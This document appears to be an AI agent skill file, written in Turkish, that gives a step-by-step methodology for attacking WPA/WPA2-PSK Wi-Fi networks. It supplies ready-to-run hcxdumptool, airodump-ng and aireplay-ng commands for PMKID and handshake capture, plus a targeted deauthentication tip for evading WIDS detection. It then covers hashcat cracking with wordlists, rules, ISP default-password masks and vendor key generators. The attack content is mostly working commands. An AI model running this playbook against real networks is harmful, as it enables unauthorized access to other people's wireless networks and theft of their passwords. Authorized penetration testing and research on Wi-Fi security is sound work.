---
name: offensive-wpa2-psk
description: "WPA/WPA2-PSK saldırı metodolojisi — hedefli yetkilendirme iptali (deauth) ile dört yönlü el sıkışma (four-way handshake) yakalama, PMKID saldırıları (istemci gerektirmez), hcxdumptool / hcxpcapngtool ile hashcat hc22000 formatına dönüştürme, sözlük, maske ve kural tabanlı GPU hızlandırmalı parola kırma, modem/üretici varsayılan PSK algoritmaları, 802.11r FT anahtar kırma ve sinyal seviyesi optimizasyonu. Kapsamdaki ağ WPA/WPA2 Personal olduğunda kullanılır — en yaygın tüketici ve KOBİ şifreleme modudur."
---

# WPA/WPA2-PSK Saldırıları

Hemen hemen tüm ev ve KOBİ Wi-Fi ağlarında kullanılan standart şifreleme modudur. Dört yönlü el sıkışmanın PMKID ve EAPOL çerçeveleri, parolayı çevrimdışı (offline) kırmak için gereken tüm kriptografik materyali sağlar — çevrimiçi deneme sınırı veya hesap kilitleme mekanizması bulunmaz.

## Hızlı İş Akışı

1. Hedef BSSID, kanal ve şifrelemeyi belirleyin (bkz. `offensive-wifi-recon`)
2. Önce PMKID yöntemini deneyin (hızlıdır ve istemci etkileşimi gerektirmez)
3. PMKID alınamazsa dört yönlü el sıkışma yakalama yöntemine geçin
4. Yakalanan paketleri hashcat uyumlu formata (`.hc22000`) dönüştürün
5. Uygun sözlük, kural ve maskelerle çevrimdışı kırma işlemini başlatın

---

## PMKID Saldırısı (Öncelikli Yöntem)

PMKID, dört yönlü el sıkışmanın ilk mesajında yer alır. Birçok Erişim Noktası (AP), sahte bir ilişkilendirme isteğine yanıt olarak PMKID değerini istemciye ihtiyaç duymadan dışarı sızdırır.

```bash
# Ortam hazırlığı
sudo airmon-ng check kill && sudo airmon-ng start wlan0
sudo iw reg set TR

# Hedeflenen AP'lerden PMKID yakalama
sudo hcxdumptool -i wlan0mon -o pmkid.pcapng \
  --enable_status=1 \
  --filterlist_ap=targets.txt --filtermode=2

# Hashcat formatına dönüştürme
hcxpcapngtool -o hash.hc22000 pmkid.pcapng
```

`targets.txt` dosyası, izinli olduğunuz hedef BSSID'leri (satır başına bir adet) içerir. Çıktı boşsa, AP PMKID üretmiyordur; dört yönlü el sıkışma yöntemine geçilmelidir.

## Dört Yönlü El Sıkışma (4-Way Handshake) Yakalama

```bash
# Kanala kilitlenip paketleri kaydet
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w handshake wlan0mon
```

Ağa bağlı bir istemci mevcutsa:

```bash
# Hedefli deauth (tek istemci, düşük paket sayısı)
sudo aireplay-ng --deauth 5 -a AA:BB:CC:DD:EE:FF -c 11:22:33:44:55:66 wlan0mon
```

El sıkışma yakalandığında airodump ekranının sağ üst köşesinde `WPA handshake: AA:BB:CC:DD:EE:FF` ibaresi belirir.

*Neden tek istemci?* Genel yayın (broadcast) deauth paketleri WIDS sistemleri tarafından anında fark edilir. Tek bir istemciye yönelik 5 paketlik kısa bir patlama genellikle yeterlidir.

## Yakalanan Paketin Doğrulanması

```bash
hcxpcapngtool -o hash.hc22000 handshake-01.cap
# "M1+M2 ... AUTHORIZED" veya "M2 ... AUTHORIZED" satırlarını kontrol edin
```

Eksik veya bozuk el sıkışmalar çevrimdışı kırma aşamasında başarısız olur; doğrulama mesajı alınana kadar yakalama tekrarlanmalıdır.

## Çevrimdışı Parola Kırma (Cracking)

### Sözlük ve Kural Tabanlı Saldırılar

```bash
hashcat -m 22000 hash.hc22000 wordlist.txt -r rules/OneRuleToRuleThemAll.rule
```

Önerilen sözlükler:
- `rockyou.txt` (temel sözlük)
- `weakpass_3` / `weakpass_4` (geniş sızıntı külliyatı)
- Hedefe özel hazırlanmış kelime listeleri (şirket adı, ürünler, adres vb.)

### Yaygın Varsayılan Kalıplar İçin Maske Saldırıları

```bash
# 10 haneli rakamlar (ISP varsayılanları — Vodafone, Superonline vb.)
hashcat -m 22000 hash.hc22000 -a 3 ?d?d?d?d?d?d?d?d?d?d

# 8 haneli rakamlar (D-Link, ZTE)
hashcat -m 22000 hash.hc22000 -a 3 ?d?d?d?d?d?d?d?d

# 8 haneli onaltılık (hexadecimal) kalıplar
hashcat -m 22000 hash.hc22000 -a 3 ?h?h?h?h?h?h?h?h
```

### Üreticiye Özel Varsayılan Parola Algoritmaları

Bazı modem üreticileri, PSK parolasını SSID ve seri numarası üzerinden matematiksel formüllerle üretir:

```bash
# UPC-XXXXXXX gibi modemler için aday anahtar üretimi
upc_keys ESSID | hashcat -m 22000 hash.hc22000 -
```

## Doğrulama Kontrol Listesi

```bash
# 1. Monitör modunu başlat
sudo airmon-ng check kill && sudo airmon-ng start wlan0
sudo iw reg set TR

# 2. Önce pasif PMKID dene
echo "AA:BB:CC:DD:EE:FF" > targets.txt
sudo hcxdumptool -i wlan0mon -o pmkid.pcapng \
  --enable_status=1 --filterlist_ap=targets.txt --filtermode=2

# 3. Dönüştür ve kırmayı dene
hcxpcapngtool -o hash.hc22000 pmkid.pcapng
hashcat -m 22000 hash.hc22000 wordlist.txt -r best64.rule

# 4. PMKID yoksa el sıkışma yakala
sudo airodump-ng -c <ch> --bssid AA:BB:CC:DD:EE:FF -w cap wlan0mon &
sudo aireplay-ng --deauth 3 -a AA:BB:CC:DD:EE:FF -c <client> wlan0mon

# 5. Dönüştür ve GPU ile kır
hcxpcapngtool -o hash.hc22000 cap-01.cap
hashcat -m 22000 hash.hc22000 wordlist.txt -r OneRuleToRuleThemAll.rule
```

---

## Temel Referanslar

- hashcat dokümantasyonu (mod 22000): hashcat.net
- hcxtools: github.com/ZerBea/hcxtools
- ZerBea PMKID araştırması (2018)
- Kaynak: https://github.com/SnailSploit/offensive-checklist/blob/main/wireless.md
